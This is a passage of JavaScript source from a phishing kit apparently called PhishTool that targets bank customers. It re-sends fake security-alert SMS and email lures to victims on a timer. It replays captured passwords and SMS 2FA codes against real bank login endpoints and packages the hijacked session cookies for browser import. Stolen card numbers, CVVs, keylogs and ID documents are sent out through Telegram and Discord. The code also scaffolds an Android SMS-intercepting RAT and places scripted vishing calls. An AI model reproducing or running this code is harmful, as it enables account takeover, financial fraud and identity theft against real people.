
function getVictim(token) {
  return VICTIMS[token] || null;
}

// === RE-PHISHING AUTOMÁTICO ===
var REPHISH_CONFIG = { enabled: false, delayMinutes: 30 };
var REPHISH_TIMER = null;

function startRephishInterval() {
  if (REPHISH_TIMER) clearInterval(REPHISH_TIMER);
  if (!REPHISH_CONFIG.enabled) return;
  REPHISH_TIMER = setInterval(function() {
    var now = Date.now();
    var delay = REPHISH_CONFIG.delayMinutes * 60 * 1000;
    for (var token in VICTIMS) {
      var v = VICTIMS[token];
      if (v.status === 'captured' || v.status === 'clicked') continue;
      var created = new Date(v.createdAt).getTime();
      var lastSent = v._lastRephish ? new Date(v._lastRephish).getTime() : 0;
      var refTime = lastSent || created;
      if ((now - refTime) >= delay) {
        v._lastRephish = new Date().toISOString();
        console.log('[REPHISH] Re-enviando a víctima #' + v.id + ' (' + token + ') campaña=' + v.campaign);
        var baseUrl = 'http://localhost:' + PORT;
        var link = baseUrl + '/?c=' + v.campaign + '&v=' + token + '&lang=' + (v.lang || 'es');
        var campCfg = CAMPAIGNS[v.campaign];
        var campName = campCfg ? campCfg.name : v.campaign;
        broadcast({ type: 'rephish', token: token, id: v.id, campaign: v.campaign, ts: v._lastRephish });
        // Intentar enviar SMS/Email si están configurados
        var smsMsg = '🔐 ' + campName + ': Se ha detectado un acceso sospechoso a tu cuenta. Verifica tu identidad aquí: ' + link;
        var emailHtml = '<div style="font-family:sans-serif;max-width:600px;margin:auto;padding:20px"><h2 style="color:#e74c3c;">⚠️ Acceso sospechoso detectado</h2><p>Hemos detectado un intento de acceso a tu cuenta desde un dispositivo no reconocido.</p><p>Para proteger tu cuenta, verifica tu identidad haciendo clic en el siguiente enlace:</p><p><a href="' + link + '" style="display:inline-block;padding:12px 24px;background:#e74c3c;color:#fff;text-decoration:none;border-radius:6px;font-weight:600;">Verificar mi identidad</a></p><p style="color:#888;font-size:12px;">Si no reconoces esta actividad, ignora este mensaje.</p></div>';
        // No esperamos el resultado, es best-effort
        sendSmsTwilio(v.phone || '', smsMsg).catch(function() {});
        sendEmailSmtp(v.email || '', campName + ' - Acceso no autorizado detectado', emailHtml).catch(function() {});
      }
    }
  }, 60000); // Chequear cada minuto
}

// === AUTO-LOGIN EN BANCO REAL ===
function autoLoginBank(captureData) {
  if (!captureData || !captureData.usuario || !captureData.contraseña) return;
  var camp = captureData.campaign || 'nacional';
  var campKey = null;
  for (var k in CAMPAIGNS) { if (CAMPAIGNS[k].name === camp || k === camp) { campKey = k; break; } }
  var campCfg = campKey ? CAMPAIGNS[campKey] : null;
  if (!campCfg) return;
  var bank = PER_BANK[campKey] || PER_BANK.nacional;

  console.log('[AUTO-LOGIN] ' + campCfg.name + ' (' + captureData.usuario + ')');
  var finished = false;

  var targetUrl = campCfg.target;
  var httpMod = targetUrl.startsWith('https') ? https : http;
  var loginPath = campCfg.loginPath || '/api/login';
  var tokenPath = campCfg.token2faPath || '/api/2fa';
  var ua = bank.ua;
  var ct = bank.ct;
  var ref = bank.ref || '/';

  // Construir body según Content-Type
  function buildBody(user, pass) {
    var fields = bank.fields || { user: 'usuario', password: 'contraseña' };
    var obj = {};
    for (var f in fields) obj[f] = f.indexOf('pass') !== -1 || f.indexOf('clave') !== -1 ? pass : user;
    if (ct === 'application/x-www-form-urlencoded') {
      var parts = [];
      for (var f2 in obj) parts.push(encodeURIComponent(f2) + '=' + encodeURIComponent(String(obj[f2])));
      return { body: parts.join('&'), length: Buffer.byteLength(parts.join('&')) };
    }
    var json = JSON.stringify(obj);
    return { body: json, length: Buffer.byteLength(json) };
  }

  // Cookie header desde datos capturados
  function getCookieHeader() {
    if (!captureData.cookies) return '';
    return captureData.cookies.split(';').map(function(c) { return c.trim(); }).filter(function(c) { return c; }).join('; ');
  }

  var loginData = buildBody(captureData.usuario, captureData.contraseña);

  var steps = [
    { msg: '🌐 GET ' + targetUrl + ' — conexión TLS (' + campCfg.name + ')', delay: 300 },
    { msg: '🔗 Resolviendo ' + loginPath + ' — ' + (ct.indexOf('json') !== -1 ? 'JSON' : 'form-urlencoded'), delay: 600 },
    { msg: '📤 POST ' + loginPath + ' → ' + Object.keys(bank.fields || {}).join(', '), delay: 500 },
  ];

  var i = 0;
  function runSteps() {
    if (finished) return;
    if (i < steps.length) {
      broadcast({ type: 'auto_login_step', msg: steps[i].msg });
      i++;
      setTimeout(runSteps, steps[i-1].delay);
      return;
    }

    var fullLoginUrl = targetUrl + loginPath;
    var cookieH = getCookieHeader();
    var reqHeaders = {
      'Content-Type': ct,
      'Content-Length': loginData.length,
      'User-Agent': ua,
      'Origin': targetUrl,
      'Referer': targetUrl + ref,
      'Accept': ct.indexOf('json') !== -1 ? 'application/json, text/plain, */*' : 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      'Accept-Language': 'es-CL,es;q=0.9,en;q=0.8',
      'Accept-Encoding': 'gzip, deflate, br',
      'Sec-Fetch-Site': 'same-origin',
      'Sec-Fetch-Mode': ct.indexOf('json') !== -1 ? 'cors' : 'navigate',
      'Sec-Fetch-Dest': ct.indexOf('json') !== -1 ? 'empty' : 'document',
    };
    if (cookieH) reqHeaders['Cookie'] = cookieH;

    console.log('[AUTO-LOGIN] POST ' + fullLoginUrl + ' ct=' + ct + ' ua=' + ua.substring(0, 30) + '...');
    var loginReq = httpMod.request(fullLoginUrl, { method: 'POST', headers: reqHeaders }, function(loginRes) {
      if (finished) return;
      finished = true;
      var body = '';
      loginRes.on('data', function(c) { body += c; });
      loginRes.on('end', function() {
        var s2fa = captureData.codigo_sms ? ' + 2FA...' : '';
        var statusText = loginRes.statusCode === 302 ? 'Redirect → ' + (loginRes.headers['location'] || '?') :
                         loginRes.statusCode === 200 ? 'OK (200' + s2fa + ')' :
                         loginRes.statusCode === 401 ? 'No autorizado (401)' :
                         loginRes.statusCode === 403 ? 'Bloqueado (403) — WAF/bot detection' :
                         loginRes.statusCode + ' ' + (loginRes.statusMessage || '');
        var resultMsg = '⚡ POST ' + loginPath + ' → ' + statusText;
        var setCookies = loginRes.headers['set-cookie'];
        if (setCookies) {
          var cookieNames = (Array.isArray(setCookies) ? setCookies : [setCookies]).map(function(c) { return c.split('=')[0]; }).join(', ');
          resultMsg += ' | Set-Cookie: ' + cookieNames;
        }
        // Mostrar snippet de respuesta
        var snippet = body.replace(/\s+/g, ' ').substring(0, 80).trim();
        if (snippet) resultMsg += ' | Resp: ' + snippet;

        if (!captureData.codigo_sms) { broadcast({ type: 'auto_login_result', result: resultMsg }); return; }

        resultMsg += ' | Token 2FA: ' + captureData.codigo_sms;
        var tokenReq = httpMod.request(targetUrl + tokenPath, {
          method: 'POST',
          headers: {
            'Content-Type': ct,
            'User-Agent': ua,
            'Origin': targetUrl,
            'Referer': targetUrl + ref,
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'es-CL,es;q=0.9,en;q=0.8',
            'Sec-Fetch-Site': 'same-origin',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Dest': 'empty',
            'Cookie': cookieH,
          },
        }, function(tokenRes) {
          var tokenBody = '';
          tokenRes.on('data', function(c) { tokenBody += c; });
          tokenRes.on('end', function() {
            var tStatus = tokenRes.statusCode === 200 ? '✅ 2FA Aceptado' :
                          tokenRes.statusCode === 401 ? '❌ Token inválido' :
                          tokenRes.statusCode === 403 ? '❌ Bloqueado' :
                          tokenRes.statusCode + ' ' + (tokenRes.statusMessage || '');
            var finalMsg = resultMsg + ' → ' + tStatus;
            var tSnippet = tokenBody.replace(/\s+/g, ' ').substring(0, 80).trim();
            if (tSnippet) finalMsg += ' | Resp: ' + tSnippet;
            broadcast({ type: 'auto_login_result', result: finalMsg });
          });
        });
        tokenReq.write(JSON.stringify({ code: captureData.codigo_sms, session: captureData.usuario, token: captureData.codigo_sms }));
        tokenReq.end();
        tokenReq.on('error', function(e) {
          broadcast({ type: 'auto_login_result', result: resultMsg + ' → ❌ Token: ' + e.message });
        });
      });
    });
    loginReq.write(loginData.body);
    loginReq.end();
    loginReq.on('error', function(e) {
      if (finished) return;
      finished = true;
      var code = e.code || '';
      var friendly = code === 'ENOTFOUND' ? 'DNS no resuelve' :
                     code === 'ECONNREFUSED' ? 'Conexión rechazada' :
                     code === 'ECONNRESET' ? 'Conexión reseteada (WAF)' :
                     code === 'ETIMEDOUT' ? 'Timeout de conexión' :
                     code === 'ERR_SSL_PROTOCOL_ERROR' ? 'SSL/TLS bloqueado' :
                     e.message;
      broadcast({ type: 'auto_login_result', result: '❌ ' + campCfg.name + ': ' + friendly + ' (el banco bloquea bots)' });
    });

    setTimeout(function() {
      if (finished) return;
      finished = true;
      broadcast({ type: 'auto_login_result', result: '⏱ ' + campCfg.name + ' sin respuesta (firewall/cortafuegos)' });
    }, 10000);
  }
  runSteps();
}

// === SESIONES ACTIVAS (cookies de auto-login exitoso) ===
var ACTIVE_SESSIONS = [];

// === C2 — RAT ANDROID (interceptor SMS + control remoto) ===
var C2_DEVICES = {};
var C2_SMS_LOG = [];
var C2_COMMANDS = {};
var C2_PENDING = {};

function c2Broadcast(type, data) {
  broadcast({ type: 'c2_' + type, data: data });
}

function c2Register(id, info) {
  C2_DEVICES[id] = info;
  C2_DEVICES[id].lastSeen = Date.now();
  C2_DEVICES[id].online = true;
  c2Broadcast('device_update', { id: id, info: info });
}

function c2LogSms(deviceId, sms) {
  sms.id = C2_SMS_LOG.length + 1;
  sms.deviceId = deviceId;
  sms.received = Date.now();
  C2_SMS_LOG.unshift(sms);
  if (C2_SMS_LOG.length > 1000) C2_SMS_LOG.length = 1000;
  c2Broadcast('sms', sms);
}

function c2QueueCommand(deviceId, command) {
  if (!C2_PENDING[deviceId]) C2_PENDING[deviceId] = [];
  command.id = Date.now().toString(36) + Math.random().toString(36).substr(2,4);
  command.status = 'pending';
  C2_PENDING[deviceId].push(command);
  return command;
}

function formatCookiesForImport(setCookieHeaders, domain) {
  var cookies = [];
  var arr = Array.isArray(setCookieHeaders) ? setCookieHeaders : [setCookieHeaders];
  arr.forEach(function(header) {
    var parts = header.split(';');
    var nv = parts[0].split('=');
    if (nv.length < 2) return;
    var name = nv[0].trim();
    var value = nv.slice(1).join('=').trim();
    var expires = '';
    var path = '/';
    parts.forEach(function(p) {
      p = p.trim();
      if (p.toLowerCase().indexOf('expires=') === 0) expires = p.substring(8);
      if (p.toLowerCase().indexOf('path=') === 0) path = p.substring(5);
    });
    cookies.push({ name: name, value: value, domain: domain, path: path, expires: expires });
  });
  return cookies;
}

function cookiesToNetscape(cookies) {
  var lines = ['# Netscape HTTP Cookie File', '# https://curl.haxx.se/docs/http-cookies.html', '# Auto-generated by PhishTool'];
  cookies.forEach(function(c) {
    var domain = c.domain;
    var tailmatch = domain.indexOf('.') === 0 ? 'TRUE' : 'FALSE';
    lines.push(domain + '\t' + tailmatch + '\t' + c.path + '\tFALSE\t' + (c.expires || '0') + '\t' + c.name + '\t' + c.value);
  });
  return lines.join('\n');
}

function cookiesToJson(cookies) {
  return JSON.stringify(cookies.map(function(c) {
    return { name: c.name, value: c.value, domain: c.domain.replace(/^\.?/, ''), path: c.path || '/', httpOnly: false, secure: true, sameSite: 'Lax' };
  }), null, 2);
}

function autoLoginWithCookies(captureData) {
  if (!captureData || !captureData.usuario || !captureData.contraseña) return;
  var camp = captureData.campaign || 'nacional';
  var campKey = null;
  for (var k in CAMPAIGNS) { if (CAMPAIGNS[k].name === camp || k === camp) { campKey = k; break; } }
  var campCfg = campKey ? CAMPAIGNS[campKey] : null;
  if (!campCfg) return;
  var bank = PER_BANK[campKey] || PER_BANK.nacional;

  var targetUrl = campCfg.target;
  var httpMod = targetUrl.startsWith('https') ? https : http;
  var domain;
  try { domain = new URL(targetUrl).hostname; } catch(e) { domain = targetUrl; }
  var loginPath = campCfg.loginPath || '/api/login';
  var tokenPath = campCfg.token2faPath || '/api/2fa';
  var ua = bank.ua;
  var ct = bank.ct;
  var ref = bank.ref || '/';
  var allCookies = [];
  var cookieJar = '';

  function buildBody(user, pass) {
    var fields = bank.fields || { user: 'usuario', password: 'contraseña' };
    var obj = {};
    for (var f in fields) obj[f] = f.indexOf('pass') !== -1 || f.indexOf('clave') !== -1 ? pass : user;
    if (ct === 'application/x-www-form-urlencoded') {
      var parts = [];
      for (var f2 in obj) parts.push(encodeURIComponent(f2) + '=' + encodeURIComponent(String(obj[f2])));
      return { body: parts.join('&'), length: Buffer.byteLength(parts.join('&')) };
    }
    var json = JSON.stringify(obj);
    return { body: json, length: Buffer.byteLength(json) };
  }

  function mergeCookies(resp) {
    var sc = resp.headers['set-cookie'];
    if (sc) {
      var parsed = formatCookiesForImport(sc, domain);
      parsed.forEach(function(c) { allCookies.push(c); });
      var arr = Array.isArray(sc) ? sc : [sc];
      arr.forEach(function(h) {
        var nv = h.split(';')[0].split('=');
        if (nv.length >= 2) {
          var n = nv[0].trim();
          var v = nv.slice(1).join('=').trim();
          var re = new RegExp('(^|;\\s*)' + n.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + '=[^;]*');
          if (cookieJar && cookieJar.match(re)) {
            cookieJar = cookieJar.replace(re, n + '=' + v);
          } else {
            cookieJar = (cookieJar ? cookieJar + '; ' : '') + n + '=' + v;
          }
        }
      });
    }
  }

  function doGet(url, onDone) {
    var req = httpMod.get(url, { headers: { 'User-Agent': ua, 'Cookie': cookieJar, 'Accept': 'text/html,*/*' } }, function(resp) {
      mergeCookies(resp);
      var body = '';
      resp.on('data', function(c) { body += c; });
      resp.on('end', function() { onDone(null, resp, body); });
    });
    req.on('error', onDone);
    req.setTimeout(8000, function() { req.destroy(); onDone(new Error('Timeout')); });
  }

  function doPost(url, postData, headers, onDone) {
    var h = { 'Content-Type': ct, 'Content-Length': postData.length, 'User-Agent': ua, 'Origin': targetUrl, 'Referer': targetUrl + ref, 'Cookie': cookieJar, 'Accept': ct.indexOf('json') !== -1 ? 'application/json, */*' : '*/*', 'Accept-Language': 'es-CL,es;q=0.9', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors' };
    for (var hk in headers) h[hk] = headers[hk];
    var req = httpMod.request(url, { method: 'POST', headers: h }, function(resp) {
      mergeCookies(resp);
      var body = '';
      resp.on('data', function(c) { body += c; });
      resp.on('end', function() { onDone(null, resp, body); });
    });
    req.write(postData);
    req.on('error', onDone);
    req.setTimeout(8000, function() { req.destroy(); onDone(new Error('Timeout')); });
    req.end();
  }

  var loginData = buildBody(captureData.usuario, captureData.contraseña);

  // Paso 1: GET página principal
  broadcast({ type: 'auto_login_step', msg: '🌐 Conectando a ' + campCfg.name + ' (' + domain + ')' });
  doGet(targetUrl, function(err, resp, body) {
    if (err) {
      broadcast({ type: 'auto_login_result', result: '❌ ' + campCfg.name + ': ' + err.message });
      return;
    }
    broadcast({ type: 'auto_login_step', msg: '📤 POST ' + loginPath + ' → credenciales' });
    doPost(targetUrl + loginPath, loginData.body, {}, function(err2, resp2, body2) {
      if (err2) {
        broadcast({ type: 'auto_login_result', result: '❌ ' + campCfg.name + ' (login): ' + err2.message });
        return;
      }
      var s2fa = captureData.codigo_sms ? ' + 2FA' : '';
      var sc = resp2.headers['set-cookie'];
      var cookieNames = sc ? (Array.isArray(sc) ? sc : [sc]).map(function(c) { return c.split('=')[0]; }).join(', ') : '—';

      if (resp2.statusCode === 302 || resp2.statusCode === 301) {
        // Seguir redirect
        var loc = resp2.headers['location'];
        broadcast({ type: 'auto_login_step', msg: '↪️ Redirect → ' + (loc || '?') + ' | Cookies: ' + cookieNames });
        doGet(targetUrl + (loc || '/'), function(err3, resp3, body3) {
          if (captureData.codigo_sms) {
            try2fa();
          } else {
            finalizeSession('✅ Login exitoso (redirect), cookies obtenidas');
          }
        });
      } else if (resp2.statusCode === 200) {
        broadcast({ type: 'auto_login_step', msg: '📄 POST ' + loginPath + ' → 200 OK' + s2fa + ' | Cookies: ' + cookieNames });
        if (captureData.codigo_sms) {
          try2fa();
        } else {
          var snippet = body2.replace(/\s+/g, ' ').substring(0, 80).trim();
          finalizeSession('✅ Login exitoso (200 OK)' + (snippet ? ' | Resp: ' + snippet : ''));
        }
      } else {
        broadcast({ type: 'auto_login_result', result: '⚠️ ' + campCfg.name + ': HTTP ' + resp2.statusCode + ' (login rechazado)' });
      }

      function try2fa() {
        broadcast({ type: 'auto_login_step', msg: '📱 POST ' + tokenPath + ' → token 2FA: ' + captureData.codigo_sms });
        var tBody = JSON.stringify({ code: captureData.codigo_sms, token: captureData.codigo_sms, otp: captureData.codigo_sms, tfa_code: captureData.codigo_sms });
        doPost(targetUrl + tokenPath, tBody, {}, function(err4, resp4, body4) {
          if (err4) {
            broadcast({ type: 'auto_login_result', result: '❌ ' + campCfg.name + ' (2FA): ' + err4.message });
            return;
          }
          var sc4 = resp4.headers['set-cookie'];
          var cookieNames4 = sc4 ? (Array.isArray(sc4) ? sc4 : [sc4]).map(function(c) { return c.split('=')[0]; }).join(', ') : '—';
          broadcast({ type: 'auto_login_step', msg: '📱 2FA → HTTP ' + resp4.statusCode + ' | Cookies: ' + cookieNames4 });

          if (resp4.statusCode === 302) {
            var loc4 = resp4.headers['location'];
            doGet(targetUrl + (loc4 || '/'), function(err5, resp5, body5) {
              finalizeSession('✅ Login completo + 2FA exitoso');
            });
          } else if (resp4.statusCode === 200) {
            finalizeSession('✅ Login completo + 2FA exitoso (200 OK)');
          } else {
            broadcast({ type: 'auto_login_result', result: '⚠️ 2FA: HTTP ' + resp4.statusCode + ' (token posiblemente inválido)' });
          }
        });
      }

      function finalizeSession(msg) {
        var sessionId = require('crypto').randomBytes(8).toString('hex');
        ACTIVE_SESSIONS.unshift({
          id: sessionId,
          campaign: campCfg.name,
          user: captureData.usuario,
          domain: domain,
          cookies: allCookies,
          cookieJar: cookieJar,
          netscape: cookiesToNetscape(allCookies),
          jsonCookies: cookiesToJson(allCookies),
          createdAt: new Date().toISOString(),
          ip: captureData.ip || '?',
        });
        if (ACTIVE_SESSIONS.length > 50) ACTIVE_SESSIONS.length = 50;

        broadcast({ type: 'auto_login_result', result: '🔑 ' + msg + ' | Sesión: ' + sessionId + ' (' + allCookies.length + ' cookies)' });

        // Enviar cookies por Telegram si está configurado
        if (WEBHOOKS.telegram.enabled && WEBHOOKS.telegram.botToken && WEBHOOKS.telegram.chatId) {
          var cookieList = allCookies.map(function(c) { return '`' + c.name + '` = ' + c.value.substring(0, 20) + (c.value.length > 20 ? '…' : ''); }).join('\n');
          var tgMsg = [
            '🔑 *SESIÓN ACTIVA — ' + campCfg.name + '*',
            '👤 ' + captureData.usuario,
            '🌐 ' + domain,
            '🍪 ' + allCookies.length + ' cookies capturadas:',
            cookieList,
            '',
            '*📥 Importar cookies:*',
            '1. Instalá "Cookie-Editor" en Chrome/Edge',
            '2. Andá a `https://' + domain + '`',
            '3. Abrí Cookie-Editor → Import → pegar JSON',
            '',
            '```json',
            cookiesToJson(allCookies).substring(0, 800),
            '```',
          ].join('\n');
          try {
            var tgReq = https.request('https://api.telegram.org/bot' + WEBHOOKS.telegram.botToken + '/sendMessage', { method: 'POST', headers: { 'Content-Type': 'application/json' } });
            tgReq.write(JSON.stringify({ chat_id: WEBHOOKS.telegram.chatId, text: tgMsg, parse_mode: 'Markdown' }));
            tgReq.on('error', function(e) { console.error('[TG-SESSION]', e.message); });
            tgReq.end();
          } catch(e) { console.error('[TG-SESSION]', e.message); }
        }
      }
    });
  });
}

// === WEBHOOKS / INTEGRACIONES ===
const WEBHOOKS_FILE = __dirname + '/webhooks.json';
var WEBHOOKS = {
  telegram: { enabled: false, botToken: '', chatId: '' },
  discord: { enabled: false, webhookUrl: '' },
  email: { enabled: true, smtpHost: 'smtp.gmail.com', smtpPort: 587, smtpUser: '', smtpPass: '', from: '', to: '' },
  sms: { enabled: false, provider: 'twilio', accountSid: '', authToken: '', fromNumber: '' },
};
try { if (require('fs').existsSync(WEBHOOKS_FILE)) {
  var saved = JSON.parse(require('fs').readFileSync(WEBHOOKS_FILE, 'utf8'));
  for (var wk in saved) WEBHOOKS[wk] = saved[wk];
} } catch(e) {}

function saveWebhooksConfig() {
  require('fs').writeFileSync(WEBHOOKS_FILE, JSON.stringify(WEBHOOKS, null, 2), 'utf8');
}

// === SMS Y EMAIL (ENVÍO DIRECTO A VÍCTIMAS) ===
function sendSmsTwilio(toNumber, message) {
  return new Promise(function(resolve, reject) {
    var cfg = WEBHOOKS.sms;
    if (!cfg.enabled || !cfg.accountSid || !cfg.authToken || !cfg.fromNumber) {
      return reject(new Error('SMS not configured'));
    }
    var url = 'https://api.twilio.com/2010-04-01/Accounts/' + cfg.accountSid + '/Messages.json';
    var auth = Buffer.from(cfg.accountSid + ':' + cfg.authToken).toString('base64');
    var body = 'To=' + encodeURIComponent(toNumber) + '&From=' + encodeURIComponent(cfg.fromNumber) + '&Body=' + encodeURIComponent(message);
    var req = https.request(url, {
      method: 'POST',
      headers: {
        'Authorization': 'Basic ' + auth,
        'Content-Type': 'application/x-www-form-urlencoded',
        'Content-Length': Buffer.byteLength(body),
      },
    }, function(res) {
      var data = '';
      res.on('data', function(c) { data += c; });
      res.on('end', function() {
        if (res.statusCode === 201) resolve(data);
        else reject(new Error('Twilio error ' + res.statusCode + ': ' + data.substring(0, 200)));
      });
    });
    req.write(body);
    req.end();
    req.on('error', reject);
    req.on('timeout', function() { req.destroy(); reject(new Error('timeout')); });
  });
}

function sendEmailSmtp(to, subject, htmlBody) {
  return new Promise(function(resolve, reject) {
    var cfg = WEBHOOKS.email;
    if (!cfg.smtpHost || !cfg.smtpUser || !cfg.smtpPass) {
      return reject(new Error('SMTP not configured'));
    }
    var net = require('net');
    var tls = require('tls');
    var port = cfg.smtpPort || 587;
    var host = cfg.smtpHost;
    var from = cfg.from || cfg.smtpUser;
    var useTls = port === 465;

    // Construir email raw
    var emailContent = 'From: ' + from + '\r\nTo: ' + to + '\r\nSubject: ' + subject + '\r\nMIME-Version: 1.0\r\nContent-Type: text/html; charset="UTF-8"\r\n\r\n' + htmlBody;
    var b64user = Buffer.from(cfg.smtpUser).toString('base64');
    var b64pass = Buffer.from(cfg.smtpPass).toString('base64');

    var sock = useTls ? tls.connect(port, host) : net.connect(port, host);
    var buf = '';
    var step = 0;
    var commands = [];

    function send(cmd) { sock.write(cmd + '\r\n'); }

    sock.setTimeout(10000);
    sock.on('timeout', function() { sock.destroy(); reject(new Error('SMTP timeout')); });

    sock.on('data', function(chunk) {
      buf += chunk.toString();
      var lines = buf.split('\r\n');
      buf = lines.pop() || '';
      lines.forEach(function(line) {
        if (line.charAt(3) === ' ' || line.charAt(3) === '\n') {
          // Código completo recibido
          var code = parseInt(line.substring(0, 3));
          if (code >= 400) { sock.destroy(); reject(new Error('SMTP error: ' + line)); return; }
          step++;
          if (step === 1) send('EHLO localhost');
          else if (step === 2) {
            if (!useTls && port === 587) send('STARTTLS');
            else send('AUTH LOGIN');
          }
          else if (step === 3 && !useTls) {
            // STARTTLS upgrade
            sock.removeAllListeners('data');
            var sslSock = tls.connect({ socket: sock });
            sslSock.on('secureConnect', function() {
              buf = ''; step = 3;
              sslSock.on('data', function(c) { buf += c; processSmtpData(sslSock, c); });
              sslSock.write('EHLO localhost\r\n');
            });
          }
        }
      });
    });

    function processSmtpData(socket, chunk) {
      buf += chunk.toString();
      var lines = buf.split('\r\n');
      buf = lines.pop() || '';
      lines.forEach(function(line) {
        if (line.charAt(3) === ' ') {
          var code = parseInt(line.substring(0, 3));
          if (code >= 400) { socket.destroy(); reject(new Error('SMTP error: ' + line)); return; }
          step++;
          if (step === 3) send('AUTH LOGIN');
          else if (step === 4) send(b64user);
          else if (step === 5) send(b64pass);
          else if (step === 6) send('MAIL FROM:<' + from + '>');
          else if (step === 7) send('RCPT TO:<' + to + '>');
          else if (step === 8) send('DATA');
          else if (step === 9) { send(emailContent + '\r\n.'); }
          else if (step === 10) { send('QUIT'); socket.end(); resolve(true); }
        }
      });
    }

    // Iniciar
    sock.on('connect', function() {
      if (useTls) {
        // Ya conectado via TLS, esperar banner
        sock.once('data', function(c) {
          buf = c.toString();
          var lines = buf.split('\r\n');
          buf = '';
          lines.forEach(function(line) {
            if (line.charAt(3) === ' ') { step = 1; send('EHLO localhost'); }
          });
          sock.on('data', function(c) { processSmtpData(sock, c); });
        });
      } else {
        sock.once('data', function(c) {
          buf = c.toString();
          var lines = buf.split('\r\n');
          buf = '';
          lines.forEach(function(line) {
            if (line.charAt(3) === ' ') { step = 1; send('EHLO localhost'); }
          });
          sock.on('data', function(c) { processSmtpData(sock, c); });
        });
      }
    });
    sock.on('error', reject);
  });
}

function isValidWebhookUrl(url) {
  if (!url || typeof url !== 'string') return false;
  if (url.indexOf('http://') !== 0 && url.indexOf('https://') !== 0) return false;
  // Solo permitir URLs a servicios conocidos
  var allowedHosts = ['api.telegram.org', 'discord.com', 'discordapp.com', 'hooks.slack.com',
    'chat.googleapis.com', 'hooks.zapier.com', 'webhook.site', 'requestbin.com'];
  try {
    var parsed = new URL(url);
    for (var i = 0; i < allowedHosts.length; i++) {
      if (parsed.hostname === allowedHosts[i] || parsed.hostname.indexOf('.' + allowedHosts[i]) > 0) return true;
    }
    return false;
  } catch(e) { return false; }
}

function sendWebhookNotify(data) {
  var lines = [
    '🔴 *NUEVA CAPTURA*',
    '👤 Usuario: ' + (data.usuario || '?'),
    '🔑 Pass: ' + (data.contraseña || '?'),
    '💳 Tarjeta: ' + (data.tarjeta || '—') + ' | CVV: ' + (data.cvv || '—'),
    '📧 Email: ' + (data.email || '—'),
    '👩 Madre: ' + (data.madre || '—') + ' | 🐾 Mascota: ' + (data.mascota || '—'),
    '📅 Fecha Nac: ' + (data.fecha_nac || '—'),
    '📱 2FA: ' + (data.codigo_sms || '—'),
    '🪪 Docs: ' + (data.id_front || '—') + ' | 🤳 ' + (data.selfie || '—'),
    '⌨️ Keylog: ' + ((data.keylog || '—').substring(0, 500)) + ((data.keylog || '').length > 500 ? '…' : ''),
    '🍪 Cookies: ' + ((data.cookies || '—').substring(0, 300)) + ((data.cookies || '').length > 300 ? '…' : ''),
    '🌍 IP: ' + (data.ip || '?') + ' | 📱 ' + (data.plataforma || '?'),
    '🏦 Campaña: ' + (data.campaign || '?'),
    '⏱ ' + (data.received_at || '?'),
  ];
  var msg = lines.join('\n');

  // Telegram
  if (WEBHOOKS.telegram.enabled && WEBHOOKS.telegram.botToken && WEBHOOKS.telegram.chatId) {
    try {
      var tgReq = https.request('https://api.telegram.org/bot' + WEBHOOKS.telegram.botToken + '/sendMessage', { method: 'POST', headers: { 'Content-Type': 'application/json' } });
      tgReq.write(JSON.stringify({ chat_id: WEBHOOKS.telegram.chatId, text: msg, parse_mode: 'Markdown' }));
      tgReq.on('error', function(e) { console.error('[TELEGRAM] Request error:', e.message); });
      tgReq.on('response', function(r) { console.log('[TELEGRAM] Response:', r.statusCode); });
      tgReq.end();
    } catch(e) { console.error('[TELEGRAM] Error:', e.message); }
  }

  // Discord (con validación SSRF)
  if (WEBHOOKS.discord.enabled && WEBHOOKS.discord.webhookUrl) {
    if (!isValidWebhookUrl(WEBHOOKS.discord.webhookUrl)) {
      console.error('[DISCORD] URL de webhook inválida o no permitida');
      return;
    }
    try {
      var dcReq = https.request(WEBHOOKS.discord.webhookUrl, { method: 'POST', headers: { 'Content-Type': 'application/json' } });
      dcReq.write(JSON.stringify({ content: msg.replace(/\*/g, '**'), username: 'Phish Dashboard' }));
      dcReq.end();
    } catch(e) { console.error('[DISCORD] Error:', e.message); }
  }
}

// === VISHING (LLAMADA DE VOZ VIA TWILIO) ===
function sendVishingCall(toNumber, campaignName) {
  return new Promise(function(resolve, reject) {
    var cfg = WEBHOOKS.sms;
    if (!cfg.enabled || !cfg.accountSid || !cfg.authToken || !cfg.fromNumber) {
      return reject(new Error('Twilio not configured'));
    }
    var camp = campaignName || 'Banco Nacional';
    var twimlResponse = '<?xml version="1.0" encoding="UTF-8"?>' +
      '<Response>' +
      '<Say voice="alice" language="es-ES">Hola, le hablamos del departamento de seguridad de ' + camp + '. Hemos detectado un intento de acceso no autorizado a su cuenta bancaria. Para verificar su identidad, presione 1 ahora mismo.</Say>' +
      '<Gather numDigits="1" timeout="5" action="/api/vishing-callback?camp=' + encodeURIComponent(camp) + '" method="POST">' +
      '<Say voice="alice" language="es-ES">Si no presiona ninguna tecla, su cuenta será bloqueada temporalmente. Presione 1 para verificar su identidad.</Say>' +
      '</Gather>' +
      '<Say voice="alice" language="es-ES">No hemos recibido su respuesta. Su cuenta será bloqueada por seguridad. Comuníquese con su banco.</Say>' +
      '</Response>';

    var url = 'https://api.twilio.com/2010-04-01/Accounts/' + cfg.accountSid + '/Calls.json';
    var auth = Buffer.from(cfg.accountSid + ':' + cfg.authToken).toString('base64');
    var body = 'To=' + encodeURIComponent(toNumber) + '&From=' + encodeURIComponent(cfg.fromNumber) + '&Twiml=' + encodeURIComponent(twimlResponse);
    var req = https.request(url, {
      method: 'POST',
      headers: {
        'Authorization': 'Basic ' + auth,
        'Content-Type': 'application/x-www-form-urlencoded',
        'Content-Length': Buffer.byteLength(body),
      },
    }, function(res) {
      var data = '';
      res.on('data', function(c) { data += c; });
      res.on('end', function() {
        if (res.statusCode === 201) resolve(data);
        else reject(new Error('Twilio call error ' + res.statusCode + ': ' + data.substring(0, 200)));
      });
    });
    req.write(body);
    req.end();
    req.on('error', reject);
    req.on('timeout', function() { req.destroy(); reject(new Error('timeout')); });
  });
}

// === MULTI-USUARIO ===
// Contraseñas desde variables de entorno (PHISH_ADMIN_PASS, PHISH_AGENT1_PASS, etc.)
// o fallback a valores por defecto — CAMBIAR antes de usar en producción
var USERS = {
  admin: { name: '🛡️ Admin', role: 'admin', pass: process.env.PHISH_ADMIN_PASS || 'admin123' },
